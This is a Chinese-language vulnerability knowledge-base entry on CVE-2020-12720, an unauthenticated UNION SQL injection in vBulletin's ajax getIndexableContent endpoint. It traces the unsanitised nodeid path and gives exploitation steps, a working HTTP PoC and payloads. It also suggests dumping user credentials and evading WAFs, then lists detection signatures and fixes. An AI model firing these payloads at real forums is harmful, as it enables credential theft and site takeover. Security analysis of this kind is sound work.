---
id: web-generic-sqli-vbulletin-nodeid-unauth-union-noclean
title: vBulletin 5.5.6pl1/5.6.0pl1/5.6.1pl1 之前 nodeId[nodeid] 未授权 UNION SQL 注入（CVE-2020-12720）：cleaner TYPE_NOCLEAN 把 nodeid 原样拼进 WHERE
type: scenario
domain: web
path: web/generic/sqli
technique: vbulletin-nodeid-unauth-union-noclean-sqli
tags:
- php
- vbulletin
- sqli
- union
- unauthenticated
- cleaner
- forum
- cve
cve:
- CVE-2020-12720
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
affected_versions: vBulletin 5.5.6pl1 之前版本；5.6.0pl1 之前的 5.6.0；5.6.1pl1 之前的 5.6.1（原文影响范围）
verification:
  verified_by: verifier-V1008
  verified_at: '2026-11-22T22:49:07+08:00'
  notes: 已逐张核对22张图与原文：端点 /ajax/api/content_infraction/getIndexableContent（图02 URL+POST）、两条payload逐字符一致、user()回显root@localhost、26列结构与rawtext=cve-2020-12720（图22）、cleaner TYPE_NOCLEAN break 链路（图13-18）均吻合；修正Library继承为Infraction extends Text extends Content（图07）。affected_versions 与原文影响范围三段一致，未改动。未实机复现PoC。dedup其余候选为不同产品SQLi，非重复。
url: /docs/web/generic/sqli/web-generic-sqli-vbulletin-nodeid-unauth-union-noclean/
draft: false
kb_aliases:
- vBulletin SQL注入
- CVE-2020-12720
- nodeId[nodeid]
- content_infraction getIndexableContent
- vB_Cleaner TYPE_NOCLEAN
- vBulletin 5.6.1 SQLi
- ajax api 未授权注入
---

## 一句话结论

vBulletin 在 5.5.6pl1 / 5.6.0pl1 / 5.6.1pl1 之前存在未授权 SQL 注入（CVE-2020-12720）：ajax API 的 `content_infraction/getIndexableContent` 接受 `nodeId[nodeid]` 数组参数，该值经 `vB_Cleaner` 以 `TYPE_NOCLEAN`（常量 0）“清洗”后原样返回，随后在 querydefs 里被直接拼进 `WHERE <table>.nodeid = $params[nodeid]`（数字上下文、无引号无转义）；攻击者无需登录即可用 UNION SELECT 把任意查询结果按 26 列回显到 JSON 响应中（原文注入 `user()` 读到 `root@localhost`）。

## 原理

- **入口**：vBulletin 5 的 ajax API 位于 `/core/vb/api/`，请求走 `ajax/api/<controller>/<method>`。`/ajax/api/content_infraction/getIndexableContent` 在默认配置下无需登录即可访问（CVE 描述中的“错误访问控制”）。
- **继承关系让 Infraction 拿到 Content 的方法**：`vB_Api_Content_Infraction extends vB_Api_Content_Text extends vB_Api_Content`；Library 侧 `vB_Library_Content_Infraction extends vB_Library_Content_Text extends vB_Library_Content`。因此对 Infraction 的 API 调用可以使用 `vB_Api_Content::getIndexableContent($nodeId)`。
- **可控值流向 SQL 的完整路径**：
  1. `vB_Api_Content::getIndexableContent($nodeId)` → `$this->library->getIndexableContent($nodeId)`；
  2. `vB_Library_Content::getIndexableContent()` 进入 `fillContentTableData(&$node)`；
  3. `fillContentTableData()` 调用 `$this->assertor->getRow('vBForum:getContentTablesData', ['tablename' => $this->tablename, 'nodeid' => $node['nodeid']])`——`nodeid` 直接取自用户提交的 `nodeId[nodeid]`；
  4. QueryDefs `vBForum_dB_MYSQL_QueryDefs::getContentTablesData()` 用 `vB::getCleaner()->cleanArray($params, ['nodeid' => vB_Cleaner::TYPE_NOCLEAN, ...])` 清洗参数；
  5. `vB_Cleaner::clean()` 判断 `$vartype < self::CONVERT_SINGLE`（100），调用 `doClean($data, $vartype)`；`doClean()` 的 `switch ($type)` 里 `TYPE_NOCLEAN`（值为 0）只有 `break`，不做任何过滤，`$data` 原样返回；
  6. 回到 querydefs：`$where[] = "$table.nodeid = $params[nodeid]"`，直接把未清洗的值拼进 WHERE，随后 `implode(' AND ', $where)` 组装 SQL 执行。
- **为什么能 UNION**：`nodeid` 处于数字上下文且无引号，payload 形如 `1 AND text.nodeid = 1 UNION SELECT ...` 即可闭合原条件并追加联合查询；查询结果按 `infraction` 表结构（26 列）映射到 API 返回对象，响应 JSON 中相应字段（如 `rawtext`）即注入数据。
- **危害**：未授权读取数据库任意数据（用户表、密码哈希、会话/token、配置等）；原文以 `user()` 与自定义字符串 `cve-2020-12720` 验证 26 列回显结构，实际可进一步读取管理员凭据接管论坛。

## 触发条件

- vBulletin 版本在影响区间：5.5.6pl1 之前、5.6.0pl1 之前的 5.6.0、5.6.1pl1 之前的 5.6.1。
- ajax API 路由可达、未打对应安全补丁；无需登录（未授权）。
- 参数需以数组形式提交：`nodeId[nodeid]=...`；响应需能回显 UNION 结果（默认 JSON 返回包含查询字段）。
- 无 WAF/规则拦截 `UNION`、`SELECT`、注释符等关键字时可以直打；有 WAF 时可用大小写/注释/编码变形。

## 利用步骤

1. 确认目标是受影响版本的 vBulletin（安装页、`/core/` 文件、响应特征或直接盲试）。
2. 直接向 ajax API 发 POST：`nodeId[nodeid]=1 AND text.nodeid = 1 UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,user(),19,20,21,22,23,24,25,26-- -`。
3. 观察 JSON 响应，注入点回显在按列顺序对应的字段中（原文 `user()` 显示为 `root@localhost`）。
4. 按 26 列结构把目标查询（如 `SELECT username,password FROM user ...`）放进 UNION，逐列读取数据。
5. 也可交给 sqlmap 等工具，注意请求体是 `nodeId[nodeid]=<payload>` 的表单格式。

## PoC

```http
POST /ajax/api/content_infraction/getIndexableContent HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

nodeId[nodeid]=1 AND text.nodeid = 1 UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,user(),19,20,21,22,23,24,25,26-- -
```

原文另一条用于确认列位与回显的 payload（`cve-2020-12720` 落在 `rawtext` 列）：

```text
nodeId[nodeid]=1 UNION SELECT 26,25,24,23,22,21,20,19,20,17,16,15,14,13,12,11,10,"cve-2020-12720",8,7,6,5,4,3,2,1;--
```

## 变体与关联

- 同类「ajax API + 未授权 UNION」：`web-generic-sqli-siteserver-ajaxcmsservice-gettitles-union-admin`（不同产品、相同思路：暴露的 ajax 方法把可控参数直接带入查询并回显）。
- 变体：其它把用户可控 `nodeid` 传入 querydefs 的 API 方法同样受影响；数值上下文可省引号，直接 `UNION SELECT`；有 WAF 时对关键字做注释/大小写/内联注释变形。
- 边界：升级到 5.5.6pl1 / 5.6.0pl1 / 5.6.1pl1 及以上后该方法不可用；关闭 ajax API 或前置 WAF 可缓解但不能替代补丁。

## 检测与防御

- 检测：请求 `/ajax/api/content_infraction/getIndexableContent` 且 `nodeId[nodeid]` 中出现 `UNION`、`SELECT`、`--`、`#`、`/*` 等特征；响应 JSON 长度异常或字段内容为数据库函数结果（如 `root@localhost`、`cve-` 标记字符串）；同一 IP 对 ajax API 的高频探测。
- 防御：升级到官方安全补丁（5.5.6pl1/5.6.0pl1/5.6.1pl1 及以上）；把 `nodeid` 按整数类型清洗（不要使用 `TYPE_NOCLEAN`），并在 querydefs 层使用参数化查询而非字符串拼接；数据库账户最小权限；对 ajax API 做鉴权与 WAF 规则。
